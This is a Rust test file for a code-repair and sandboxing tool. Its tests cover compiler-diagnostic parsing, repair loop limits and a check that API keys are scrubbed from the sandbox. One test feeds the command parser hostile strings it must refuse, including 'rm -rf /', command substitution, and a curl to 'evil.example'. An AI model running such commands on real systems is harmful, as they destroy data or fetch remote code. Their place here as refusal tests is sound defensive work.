mod common;

use std::collections::BTreeMap;
use std::time::Duration;

use common::*;
use context_builder_core::compile::load_ir;
use context_builder_core::repair::{
    ImmutabilityLockGuard, RepairFsm, RepairOutcome, fingerprint_0x0d,
};
use context_builder_core::sandbox::{
    SandboxMode, parse_command_line, resolve_backend, run_command_line,
};
use context_builder_core::stage1::build_waves;
use context_builder_core::synth::block_a;
use context_builder_core::toolchain::{parse_diagnostics, parse_test_stats};
use tempfile::TempDir;

#[test]
fn rustc_tsc_go_gcc_python_diagnostics_map_to_repo_relative_files() {
    let rustc = "error[E0308]: mismatched types\n --> src/num.rs:12:9\n  |\n";
    let d = parse_diagnostics(rustc);
    assert_eq!((d[0].file.as_str(), d[0].line), ("src/num.rs", 12));
    let tsc = "src/a/b.ts(7,3): error TS2322: Type 'string' is not assignable to type 'number'.";
    let d = parse_diagnostics(tsc);
    assert_eq!((d[0].file.as_str(), d[0].line), ("src/a/b.ts", 7));
    let go = "./main.go:21:2: undefined: foo\n";
    let d = parse_diagnostics(go);
    assert_eq!((d[0].file.as_str(), d[0].line), ("main.go", 21));
    let gcc = "src/x.c:5:10: error: expected ';' before '}' token\n";
    let d = parse_diagnostics(gcc);
    assert_eq!((d[0].file.as_str(), d[0].line), ("src/x.c", 5));
    let py = "Traceback (most recent call last):\n  File \"pkg/mod.py\", line 33, in f\n    raise ValueError()\n";
    let d = parse_diagnostics(py);
    assert_eq!((d[0].file.as_str(), d[0].line), ("pkg/mod.py", 33));
    let panic = "thread 'tests::x' panicked at src/num.rs:44:9:\nassertion failed";
    let d = parse_diagnostics(panic);
    assert_eq!((d[0].file.as_str(), d[0].line), ("src/num.rs", 44));
}

#[test]
fn test_runner_summaries_are_parsed_for_cargo_jest_pytest() {
    let c = parse_test_stats("test result: ok. 11 passed; 1 failed; 2 ignored; 0 measured\n");
    assert_eq!((c.passed, c.failed, c.ignored), (11, 1, 2));
    let two = parse_test_stats(
        "test result: ok. 3 passed; 0 failed; 0 ignored\ntest result: ok. 2 passed; 0 failed; 0 ignored\n",
    );
    assert_eq!(two.passed, 5);
    let j = parse_test_stats("Tests:       1 failed, 7 passed, 8 total\n");
    assert_eq!((j.passed, j.failed), (7, 1));
    let p = parse_test_stats("=== 2 failed, 9 passed in 0.31s ===\n");
    assert_eq!((p.passed, p.failed), (9, 2));
}

#[test]
fn oracle_command_lines_reject_shell_syntax_and_unknown_programs() {
    assert_eq!(
        parse_command_line("cargo build && cargo test")
            .unwrap()
            .len(),
        2
    );
    for bad in [
        "cargo test; rm -rf /",
        "cargo test | tee out",
        "cargo test > out",
        "echo $(whoami)",
        "cargo test `id`",
        "cargo test & calc",
    ] {
        let e = parse_command_line(bad)
            .err()
            .unwrap_or_else(|| panic!("`{bad}` must be refused"));
        assert_eq!(e.exit_code(), 3);
    }
    assert!(parse_command_line("curl http://evil.example/x").is_err());
    assert!(parse_command_line("bash -c id").is_err());
}

#[test]
fn diagnostic_fingerprint_ignores_volatile_tokens_but_not_body_changes() {
    let cands = vec!["u_aaaaaaaaaa".to_owned()];
    let mut b1 = BTreeMap::new();
    b1.insert("u_aaaaaaaaaa".to_owned(), "x + 1".to_owned());
    let e1 = "error[E0308]: mismatched types\n --> src/num.rs:12:9 finished in 0.31s at 0x7ffd1234";
    let e2 = "error[E0308]: mismatched types\n --> src/num.rs:97:9 finished in 8.77s at 0x7ffd9999";
    assert_eq!(
        fingerprint_0x0d(e1, &cands, &b1),
        fingerprint_0x0d(e2, &cands, &b1)
    );
    let mut b2 = b1.clone();
    b2.insert("u_aaaaaaaaaa".to_owned(), "x + 2".to_owned());
    assert_ne!(
        fingerprint_0x0d(e1, &cands, &b1),
        fingerprint_0x0d(e1, &cands, &b2)
    );
}

#[test]
fn repair_fsm_breaks_on_duplicate_fingerprint_exhaustion_and_divergence() {
    let t = vec![("m.rs".to_owned(), "u_1".to_owned())];
    let mut f = RepairFsm::new();
    assert!(matches!(
        f.begin_round("fp1", &t, 3),
        RepairOutcome::Continue
    ));
    assert!(matches!(
        f.begin_round("fp1", &t, 3),
        RepairOutcome::CircuitBrokenDuplicateFingerprint
    ));

    let mut f = RepairFsm::new();
    for i in 0..3 {
        assert!(matches!(
            f.begin_round(&format!("a{i}"), &t, 1),
            RepairOutcome::Continue
        ));
    }
    assert!(matches!(
        f.begin_round("a9", &t, 1),
        RepairOutcome::Exhausted(_)
    ));

    let mut f = RepairFsm::new();
    assert!(matches!(
        f.begin_round("d0", &t, 1),
        RepairOutcome::Continue
    ));
    assert!(matches!(
        f.begin_round("d1", &t, 2),
        RepairOutcome::Continue
    ));
    assert!(matches!(
        f.begin_round("d2", &t, 3),
        RepairOutcome::Diverging
    ));
}

#[tokio::test]
async fn immutability_guard_only_admits_blu_uids_of_the_module() {
    let repo = TempDir::new().unwrap();
    write_tiny(repo.path());
    let work = TempDir::new().unwrap();
    let p = pack(repo.path(), work.path()).await;
    let b = load_ir(&p.ir).unwrap();
    let g = ImmutabilityLockGuard::new(&b);
    let (mi, m) = b
        .modules
        .iter()
        .enumerate()
        .find(|(_, m)| m.rel_path == "src/num.rs")
        .unwrap();
    let blu = m
        .units
        .iter()
        .find(|u| !u.is_verbatim())
        .unwrap()
        .uid()
        .0
        .clone();
    assert!(g.check_patch(mi, &blu).is_ok());
    let verb = b
        .modules
        .iter()
        .flat_map(|m| m.units.iter())
        .find(|u| u.is_verbatim())
        .unwrap();
    let vi = b
        .modules
        .iter()
        .position(|m| m.units.iter().any(|u| u.uid() == verb.uid()))
        .unwrap();
    assert_eq!(g.check_patch(vi, &verb.uid().0).unwrap_err().exit_code(), 3);
    assert_eq!(
        g.check_patch(mi, "u_ffffffffff").unwrap_err().exit_code(),
        3
    );
}

#[tokio::test]
async fn kahn_waves_order_dependencies_first_and_block_a_is_a_stable_prefix() {
    let repo = TempDir::new().unwrap();
    write_tiny(repo.path());
    let work = TempDir::new().unwrap();
    let p = pack(repo.path(), work.path()).await;
    let b = load_ir(&p.ir).unwrap();
    let w = build_waves(&b);
    let wave_of = |path: &str| {
        let i = b.modules.iter().position(|m| m.rel_path == path).unwrap();
        w.waves.iter().position(|ws| ws.contains(&i)).unwrap()
    };
    assert!(wave_of("src/num.rs") < wave_of("src/stats.rs"));
    assert!(w.sccs.is_empty());
    assert_eq!(
        block_a(&b),
        block_a(&b),
        "Block A is a pure function of the bundle"
    );

    // every request in a real run carries the byte-identical system block
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer};
    let bodies = original_bodies(&p.ir, repo.path());
    let m = MockLlm::new(bodies, Script::default());
    let systems = m.systems.clone();
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/chat/completions"))
        .respond_with(m)
        .mount(&server)
        .await;
    context_builder_core::compile::compile(context_builder_core::compile::CompileOptions {
        ir: p.ir.clone(),
        out: work.path().join("o"),
        oracle: Some(p.oracle.clone()),
        sandbox: sandbox(),
        allow_host_exec: true,
        llm: Some(llm_for(&server.uri(), 1.0, 0.0, 0.0)),
        force: true,
        ..Default::default()
    })
    .await
    .unwrap();
    let s = systems.lock().unwrap();
    assert!(s.len() >= 2);
    assert!(
        s.iter().all(|x| x == &s[0]),
        "system block must be byte-identical for KV-cache reuse"
    );
}

#[test]
fn sandbox_scrubs_api_keys_from_native_tool_environments() {
    let dir = TempDir::new().unwrap();
    std::fs::create_dir_all(dir.path().join("src")).unwrap();
    std::fs::write(
        dir.path().join("Cargo.toml"),
        "[package]\nname = \"envprobe\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    std::fs::write(
        dir.path().join("src/lib.rs"),
        "#[cfg(test)]\nmod t {\n    #[test]\n    fn keys_are_not_inherited() {\n        for k in [\"DEEPSEEK_API_KEY\", \"OPENAI_API_KEY\", \"ANTHROPIC_API_KEY\", \"GEMINI_API_KEY\", \"CONTEXT_BUNDLER_API_KEY\"] {\n            assert!(std::env::var(k).is_err(), \"{k} leaked into the sandbox\");\n        }\n    }\n}\n",
    )
    .unwrap();
    // SAFETY: this test is the only one in this binary that reads these variables.
    unsafe {
        std::env::set_var("DEEPSEEK_API_KEY", "sk-test-not-real");
        std::env::set_var("OPENAI_API_KEY", "sk-test-not-real");
    }
    let backend = resolve_backend(SandboxMode::Auto, true).unwrap();
    let target = dir
        .path()
        .join("..")
        .join(format!("envprobe-target-{}", std::process::id()));
    let r = run_command_line(
        &backend,
        dir.path(),
        "cargo test --offline",
        Duration::from_secs(300),
        Some(&target),
    )
    .unwrap();
    let _ = std::fs::remove_dir_all(&target);
    assert!(r.ok(), "{}", r.combined());
    assert!(r.combined().contains("1 passed"));
}
